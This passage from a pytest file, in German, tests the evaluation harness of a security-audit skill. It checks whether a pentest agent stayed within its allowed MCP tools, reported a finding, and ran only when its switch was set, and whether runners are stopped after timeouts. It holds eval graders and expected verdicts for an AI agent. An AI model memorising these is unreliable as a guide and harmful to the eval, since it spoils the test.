    (_pentest_fall({"kategorie": "A03"}), ("DYN-TF2-D1", "nicht gefunden"), 0),
    (_pentest_fall(init=[{**PENTEST_INIT, "tools": ["mcp__pentest__anfrage", "mcp__pentest__kandidat_melden", "Bash"]}]), ("DYN-TF2-D2", "tools"), 0),   # fremdes Werkzeug in Init
    (_pentest_fall(init=[{**PENTEST_INIT, "tools": ["mcp__pentest__anfrage"]}]), ("DYN-TF2-D2", "tools"), 0),         # `kandidat_melden` fehlt: der Agent kann nichts melden
    (_pentest_fall(init=[{**PENTEST_INIT, "mcp_servers": [{"name": "pentest"}, {"name": "fremd"}]}]), ("DYN-TF2-D2", "mcp_servers"), 0),
    (_pentest_fall(init=[{**PENTEST_INIT, "mcp_servers": []}]), ("DYN-TF2-D2", "mcp_servers"), 0),
    (_pentest_fall(init=[]), ("DYN-TF2-D2", "init.json"), 0),                                                         # keine Belegdatei gelesen (Ablage oder Pfad falsch)
    (_pentest_fall(init=[None]), ("DYN-TF2-D2", "init.json"), 0),                                                     # nicht lesbar
    (_pentest_fall(aufrufe=[]), ("DYN-TF2-D2", "tools/call"), 0),
    (_pentest_fall(aufrufe=[{"name": "Bash", "arguments": {}}]), ("DYN-TF2-D2", "außerhalb"), 0),                     # der Server sah einen Aufruf außerhalb des Vertrags
    (_pentest_fall(aufrufe=[{"arguments": {}}]), ("DYN-TF2-D2", "außerhalb"), 0),
    (_pentest_fall(anfragen=[]), ("DYN-TF2-D2", "HTTP-Status"), 0),                                                   # kaputter Werkzeugweg: sonst grün ohne einen Request
    (_pentest_fall(anfragen=[{"nr": 1, "status": None, "exit": 2}]), ("DYN-TF2-D2", "HTTP-Status"), 0),              # Instanz nie erreicht
    (_pentest_fall(anfragen=[{"nr": 1, "status": "200"}, {"nr": 2, "status": True}, {"nr": 3, "status": 99}, {"nr": 4, "status": 600}]), ("DYN-TF2-D2", "HTTP-Status"), 0),
    (_pentest_fall(anfragen=[{"nr": 1, "status": None}, {"nr": 2, "status": 404}]), None, 0),                         # ein Request mit Status genügt
    # Ruling Task 9: der Stream ist kein Gate. Die CLI weist fremde und erfundene Namen ab („No such tool available“); sie zählen nur als Hinweis.
    (_pentest_fall(stream=[_name("mcp__pentest__erfunden")]), None, 1),                                               # erfundener `mcp__pentest__*`-Name: grün
    (_pentest_fall(stream=[_name("Bash"), _name("WebFetch", "n2")]), None, 1),                                        # fremde Namen: grün, ein Hinweis (zählt beide)
    (_pentest_fall(stream=[_name("mcp__pentest__anfrage"), _name("mcp__pentest__kandidat_melden", "n2")]), None, 0),
])
def test_pruefe_pentest(erwartung, fall, erwartet, hinweise):
    """DYN-TF2-D1 (L7 mit `quelle` ⊇ pentest-agent und `bestätigt`) und DYN-TF2-D2 (Init nur die zwei Werkzeuge des Servers `pentest`, protokollierte Aufrufe nur
    `anfrage`/`kandidat_melden`, mindestens ein Request mit HTTP-Status; Spec § 4.9, § 4.10 Nr. 11). Fängt einen kaputten Agentenweg, der sonst ein
    grünes Eval ergäbe. Namen im Stream sind kein Gate (Ruling Task 9), nur ein gezählter Hinweis."""
    bericht, belege = fall
    fehler = auswertung.pruefe_pentest(bericht, erwartung, belege)
    assert set(fehler) == {"DYN-TF2-D1", "DYN-TF2-D2"}
    if erwartet is None:
        assert fehler == {"DYN-TF2-D1": [], "DYN-TF2-D2": []}, fehler
    else:
        schluessel, text = erwartet
        andere = ({"DYN-TF2-D1", "DYN-TF2-D2"} - {schluessel}).pop()
        assert any(text in f for f in fehler[schluessel]), fehler
        assert fehler[andere] == [], fehler                                                                             # genau der betroffene Schlüssel ist rot
    assert len(auswertung.pentest_hinweise(belege)) == hinweise


def test_pruefe_pentest_ohne_luecke_in_erwartung(erwartung):
    """Eine Erwartung ohne Lücke mit `dod` DYN-TF2-D1 ist nicht erfüllt (leere Erwartung), nicht still grün."""
    ohne_l7 = {**erwartung, "eintraege": [e for e in erwartung["eintraege"] if e["id"] != "L7"]}
    bericht, belege = _pentest_fall()
    assert any(auswertung.ERWARTUNG_LEER in f for f in auswertung.pruefe_pentest(bericht, ohne_l7, belege)["DYN-TF2-D1"])


def test_auswerten_pentest_schluessel(bericht, erwartung, stream):
    """Mit `dynamisch` und `"pentest": true` gelten DYN-TF2-D1 und D2 (statt D6); ohne Bericht und ohne Belege sind beide rot; Hinweise zum Stream
    stehen in den Details von D2, ohne es rot zu machen."""
    rot = alles(bericht, erwartung, stream, dynamisch=True)
    assert {"DYN-TF2-D1", "DYN-TF2-D2"} <= set(rot["dod"]) and "DYN-TF2-D6" not in rot["dod"] and rot["ok"] is False
    assert rot["dod"]["DYN-TF2-D1"]["ok"] is False and rot["dod"]["DYN-TF2-D2"]["ok"] is False                        # Bericht ohne L7-Befund, keine Belege
    kaputt = alles(None, erwartung, stream, dynamisch=True)["dod"]
    assert kaputt["DYN-TF2-D1"] == {"ok": False, "details": ["kein Bericht"]} and kaputt["DYN-TF2-D2"] == {"ok": False, "details": ["kein Bericht"]}
    _, belege = _pentest_fall()
    l7 = copy.deepcopy(befund(bericht, "src/routes/projects.js")) | {"id": "S-70", "datei": "src/routes/debug.js", "kategorie": "A05", "quelle": ["reviewer", "pentest-agent"]}
    gut = {**bericht, "befunde": bericht["befunde"] + [l7]}                                                            # schemagültig: das ganze Eval ist grün
    ok = alles(gut, erwartung, stream, dynamisch=True, pentest_belege=belege)
    assert ok["dod"]["DYN-TF2-D1"] == {"ok": True, "details": []} and ok["dod"]["DYN-TF2-D2"] == {"ok": True, "details": []}
    assert ok["ok"] is True
    belege["stream"] = [_name("Bash")]
    hinweis = alles(gut, erwartung, stream, dynamisch=True, pentest_belege=belege)["dod"]["DYN-TF2-D2"]
    assert hinweis["ok"] is True and len(hinweis["details"]) == 1 and hinweis["details"][0].startswith("Hinweis:")
    assert "DYN-TF2-D1" not in alles(gut, {**erwartung, "pentest": False}, stream, dynamisch=True)["dod"]            # ohne `pentest: true` keine Pentest-Schlüssel


@pytest.mark.parametrize("zusatz, spuren, rot", [
    ([], [], False),
    ([bash("a", "python3 -I /skill/scripts/poc.py neu"), bash("b", "ls /skill/scripts/pentest.py")], [], False),       # ein Name im Befehl ist kein Aufruf
    ([bash("p1", "python3 -I /skill/scripts/pentest.py starten --lauf 0a1b2c3d --auftrag /a.json --repo /r")], [], True),
    ([bash("p2", "python3 -I /skill/scripts/pentest.py warten --lauf 0a1b2c3d")], [], True),
    ([bash("r1", "python3 -I /skill/scripts/replay.py starten --lauf 0a1b2c3d")], [], True),                         # auch der Replay: beides startet `claude`
    ([], ["pentest/agent.aufrufe.jsonl"], True),                                                                      # Agentenprotokoll
    ([], ["pentest/kandidaten.jsonl"], True),                                                                         # irgendeine Datei des Pentest-Ordners
    ([], ["pentest/ (leerer Ordner)"], True),
])
def test_ohne_dynamisch_keine_pentest_spur(bericht, erwartung, stream, zusatz, spuren, rot):
    """DYN-TF2-D6 (ohne Schalter, fixture-web): kein Agentenprotokoll, keine Datei in `<basisname>-dynamisch/pentest/`, im Stream kein Aufruf von `pentest.py`
    oder `replay.py`. Fängt: der Agent startet ohne den Schalter (belastet das Abo des Users, schickt Antworten der Testinstanz an Anthropic). Die übrigen
    Schlüssel bleiben davon unberührt."""
    belege = {"init": [], "aufrufe": [], "anfragen": [], "stream": [], "spuren": spuren}
    e = alles(bericht, erwartung, stream + zusatz, pentest_belege=belege)
    assert "DYN-TF2-D6" in e["dod"] and not {"DYN-TF2-D1", "DYN-TF2-D2", "DYN-TF1-D12"} & set(e["dod"])
    assert e["dod"]["DYN-TF2-D6"]["ok"] is (not rot), e["dod"]["DYN-TF2-D6"]
    assert e["ok"] is (not rot)                                                                                       # nur D6 kippt das Eval
    if rot:
        assert e["dod"]["DYN-TF2-D6"]["details"]
    assert alles(None, erwartung, stream)["dod"]["DYN-TF2-D6"] == {"ok": False, "details": ["kein Bericht"]}


def test_ohne_dynamisch_pentest_aufruf_tief_verschachtelt(bericht, erwartung, stream):
    """Ein Ereignis, das zu tief verschachtelt ist, kann einen `pentest.py`-Aufruf verbergen: rot statt still grün."""
    wert = bash("x", "python3 -I /skill/scripts/pentest.py starten --lauf 0a1b2c3d")
    for _ in range(60):
        wert = {"n": wert}
    e = alles(bericht, erwartung, stream + [{"type": "user", "message": wert}])
    assert e["dod"]["DYN-TF2-D6"]["ok"] is False and any("zu tief" in d for d in e["dod"]["DYN-TF2-D6"]["details"])


def test_replay_belege_lesen(tmp_path):
    """`run_eval._replay_belege` liest `<basisname>-dynamisch/replay/` neben dem Bericht (nicht irgendeinen Ordner), nur reguläre Dateien."""
    assert run_eval._replay_belege(None) == ([], [])
    bericht = tmp_path / "repo-2026-11-30-abc1234.json"
    replay = tmp_path / "repo-2026-11-30-abc1234-dynamisch" / "replay"
    fremd = tmp_path / "anderer-dynamisch" / "replay"
    for ordner in (replay, fremd):
        ordner.mkdir(parents=True)
    (replay / "S-1-v1.init.json").write_text(json.dumps(REPLAY_INIT), encoding="utf-8")
    (replay / "S-1-v2.init.json").write_text("{kaputt", encoding="utf-8")
    (replay / "S-1-v1.aufrufe.jsonl").write_text(json.dumps(REPLAY_AUFRUF) + "\n\nkein json\n" + json.dumps([1]) + "\n" + json.dumps(REPLAY_AUFRUF) + "\n", encoding="utf-8")
    (replay / "S-1-v1.stream.jsonl").write_text('{"type": "system"}\n', encoding="utf-8")                        # kein Beleg dieser Prüfung
    (replay / "S-1-v3.init.json").symlink_to(fremd / "S-1-v3.init.json")                                         # Symlink: nicht gelesen, nicht gefolgt
    (fremd / "S-1-v1.init.json").write_text(json.dumps(REPLAY_INIT), encoding="utf-8")
    (fremd / "S-1-v1.aufrufe.jsonl").write_text(json.dumps(REPLAY_AUFRUF) + "\n", encoding="utf-8")
    inits, aufrufe = run_eval._replay_belege(str(bericht))
    assert sorted(inits, key=lambda x: x is None) == [REPLAY_INIT, None, None]                                      # eine gültige, eine kaputte, ein Symlink
    assert aufrufe == [REPLAY_AUFRUF, REPLAY_AUFRUF]
    assert run_eval._replay_belege(str(tmp_path / "ohne-belege.json")) == ([], [])                                  # kein Ordner: leer, kein Fehler


def test_pentest_belege_lesen(tmp_path):
    """`run_eval._pentest_belege` liest `<basisname>-dynamisch/pentest/` neben dem Bericht (nicht irgendeinen Ordner), nur reguläre Dateien, und meldet
    jede Datei des Ordners als Spur (für DYN-TF2-D6). Fängt: falscher Ordner oder Dateiname (D2 wäre immer rot, D6 grün trotz eines gelaufenen Agenten)."""
    leer = {"init": [], "aufrufe": [], "anfragen": [], "stream": [], "spuren": []}
    assert run_eval._pentest_belege(None) == leer
    bericht = tmp_path / "repo-2026-12-01-abc1234.json"
    pentest = tmp_path / "repo-2026-12-01-abc1234-dynamisch" / "pentest"
    fremd = tmp_path / "anderer-dynamisch" / "pentest"
    for ordner in (pentest, fremd):
        ordner.mkdir(parents=True)
    assert run_eval._pentest_belege(str(bericht))["spuren"] == ["pentest/ (leerer Ordner)"]                          # Ordner ohne Dateien ist trotzdem eine Spur
    (pentest / "agent.init.json").write_text(json.dumps(PENTEST_INIT), encoding="utf-8")
    (pentest / "agent.aufrufe.jsonl").write_text(json.dumps(PENTEST_AUFRUFE[0]) + "\n\nkein json\n" + json.dumps([1]) + "\n" + json.dumps(PENTEST_AUFRUFE[1]) + "\n", encoding="utf-8")
    (pentest / "agent.anfragen.jsonl").write_text(json.dumps(PENTEST_ANFRAGEN[0]) + "\n", encoding="utf-8")
    (pentest / "agent.stream.jsonl").write_text(json.dumps(_name("Bash")) + "\n{abgeschnitten", encoding="utf-8")
    (pentest / "kandidaten.jsonl").write_text("{}\n", encoding="utf-8")                                                # kein Beleg dieser Prüfung, aber eine Spur
    (pentest / "agent.fremd.init.json").symlink_to(fremd / "x.init.json")                                              # Symlink: nicht gelesen, nicht gefolgt
    (fremd / "x.init.json").write_text(json.dumps(PENTEST_INIT), encoding="utf-8")
    (fremd / "agent.aufrufe.jsonl").write_text(json.dumps(PENTEST_AUFRUFE[0]) + "\n", encoding="utf-8")
    belege = run_eval._pentest_belege(str(bericht))
    assert sorted(belege["init"], key=lambda x: x is None) == [PENTEST_INIT, None]                                     # eine gültige, ein Symlink
    assert belege["aufrufe"] == PENTEST_AUFRUFE and belege["anfragen"] == PENTEST_ANFRAGEN
    assert belege["stream"] == [_name("Bash")]
    assert belege["spuren"] == ["pentest/agent.anfragen.jsonl", "pentest/agent.aufrufe.jsonl", "pentest/agent.fremd.init.json", "pentest/agent.init.json",
                                "pentest/agent.stream.jsonl", "pentest/kandidaten.jsonl"]
    assert run_eval._pentest_belege(str(tmp_path / "ohne-belege.json")) == leer                                        # kein Ordner: leer, kein Fehler


@pytest.mark.parametrize("art", sorted(run_eval.PROMPTS))
def test_run_eval_dynamisch_schalter(ev, capsys, art):
    """`--dynamisch` kommt im Prompt, in den Rechten (Regeln für `replay.py` und `pentest.py`), im Standard-Timeout und in den Schlüsseln `DYN-TF2-D1`/`D2` an, ohne den
    Schalter nirgends (dort gilt `DYN-TF2-D6`). Ein verlorener Schalter zeigt sich sonst erst nach Stunden Abo-Kontingent."""
    ev.monkeypatch.setenv("TMPDIR", os.path.realpath(ev.tmp / "tmp"))              # das echte `replay.py`/`pentest.py stoppen` im `finally` sieht nur den Temp-Ordner des Tests
    ev.modus("bericht")
    assert run_eval.main(["--fixture", "fixture-web", "--prompt-art", art, "--dynamisch"]) == 1                     # fixture-web hat keinen L7-Befund vom Pentest-Agenten
    ausgabe = capsys.readouterr()
    e = json.loads(ausgabe.out)
    lauf = ev.aufrufe(smoke=False)[0]
    skill = os.path.realpath(os.path.join(e["lauf"]["repo"], ".claude", "skills", "security-audit-eval"))
    if art == "slash":
        assert e["lauf"]["prompt"] == "/security-audit-eval repo-konfig-geprueft dynamisch"
    else:
        assert e["lauf"]["prompt"] == "Nutze den Skill security-audit-eval auf diesem Repo mit dem Schalter repo-konfig-geprueft und dem Schalter dynamisch."
    assert lauf["args"][1] == e["lauf"]["prompt"]
    erlaubt = lauf["args"][lauf["args"].index("--allowedTools") + 1:]
    assert f"Bash(python3 -I {skill}/scripts/replay.py *)" in erlaubt and f"Bash(python3 -I {skill}/scripts/pentest.py *)" in erlaubt
    assert "Timeout 7200 s" in ausgabe.err
    assert e["dod"]["DYN-TF2-D1"]["ok"] is False and e["dod"]["DYN-TF2-D2"]["ok"] is False and e["ok"] is False
    assert "DYN-TF1-D12" not in e["dod"] and "DYN-TF2-D6" not in e["dod"]                                           # D12 nur bei `"replay": true`, D6 nur ohne Schalter
    assert run_eval.main(["--fixture", "fixture-web", "--prompt-art", art, "--timeout", "100", "--dynamisch"]) == 1
    assert "Timeout 100 s" in capsys.readouterr().err                                                                # ausdrücklicher Wert gilt
    assert run_eval.main(["--fixture", "fixture-web", "--prompt-art", art]) == 0
    ausgabe = capsys.readouterr()
    ohne = json.loads(ausgabe.out)["dod"]
    assert ohne["DYN-TF2-D6"] == {"ok": True, "details": []} and "Timeout 5400 s" in ausgabe.err
    assert not {"DYN-TF1-D12", "DYN-TF2-D1", "DYN-TF2-D2"} & set(ohne)
    angeblich = ev.aufrufe(smoke=False)[-1]
    assert not any("replay.py" in a or "pentest.py" in a for a in angeblich["args"]) and "dynamisch" not in angeblich["args"][1]
    ev.monkeypatch.setenv("FAKE_CLAUDE_PENTEST_SPUR", "1")                                                           # der Agent läuft trotzdem: D6 liest die Spur auch ohne `--dynamisch`
    assert run_eval.main(["--fixture", "fixture-web", "--prompt-art", art]) == 1
    d6 = json.loads(capsys.readouterr().out)["dod"]["DYN-TF2-D6"]
    assert d6["ok"] is False and any("agent.aufrufe.jsonl" in d for d in d6["details"])


def test_run_eval_stoppt_runner_im_finally(ev, capsys, monkeypatch):
    """Nach einem Timeout geht jede Lauf-ID aus dem Stream (`poc.py neu`) an `replay.py stoppen` und an `pentest.py stoppen`; ohne `--dynamisch` ruft `run_eval`
    beides nie auf. Sonst bliebe ein Runner samt `claude`-Kind verwaist, der das Abo weiter belastet."""
    gestoppt = []
    monkeypatch.setattr(run_eval, "_replay_stoppen", lambda laeufe, env, cwd: gestoppt.append(("replay", sorted(laeufe))) or True)
    monkeypatch.setattr(run_eval, "_pentest_stoppen", lambda laeufe, env, cwd: gestoppt.append(("pentest", sorted(laeufe))) or True)
    ev.modus("haengt")
    assert run_eval.main(["--fixture", "fixture-web", "--timeout", "2", "--dynamisch"]) == 1
    capsys.readouterr()
    assert sorted(gestoppt) == [("pentest", ["0a1b2c3d"]), ("replay", ["0a1b2c3d"])]
    gestoppt.clear()
    assert run_eval.main(["--fixture", "fixture-web", "--timeout", "2"]) == 1
    assert gestoppt == []


def test_replay_stoppen_ruft_replay_py(tmp_path, monkeypatch):
    """`_replay_stoppen` startet das echte `replay.py stoppen --lauf <id>` (ohne Runner: Exit 0, `nichts`); ein Aufruf, den `replay.py` ablehnt (Exit ≠ 0), ergibt False."""
    env = {"PATH": "/usr/bin:/bin", "HOME": str(tmp_path / "home"), "TMPDIR": str(tmp_path / "tmp")}
    (tmp_path / "home").mkdir()
    (tmp_path / "tmp").mkdir()
    assert run_eval._replay_stoppen({"0a1b2c3d", "ffffffff"}, env, str(tmp_path)) is True
    assert run_eval._replay_stoppen({"kein-lauf"}, env, str(tmp_path)) is False                                      # `--lauf` nur 8 Hex-Zeichen: Exit 2


def test_pentest_stoppen_ruft_pentest_py(tmp_path):
    """`_pentest_stoppen` startet das echte `pentest.py stoppen --lauf <id>` (ohne Runner: Exit 0, `nichts`); ein Aufruf, den `pentest.py` ablehnt (Exit ≠ 0), ergibt False.
    Fängt: ein Tippfehler in Skriptname oder Unterbefehl bliebe sonst eine Warnung auf stderr, und der Pentest-Runner hielte nach einem Abbruch das Abo weiter."""
    env = {"PATH": "/usr/bin:/bin", "HOME": str(tmp_path / "home"), "TMPDIR": str(tmp_path / "tmp")}
    (tmp_path / "home").mkdir()
    (tmp_path / "tmp").mkdir()
    assert run_eval._pentest_stoppen({"0a1b2c3d", "ffffffff"}, env, str(tmp_path)) is True
    assert run_eval._pentest_stoppen({"kein-lauf"}, env, str(tmp_path)) is False                                     # `--lauf` nur 8 Hex-Zeichen: Exit 2
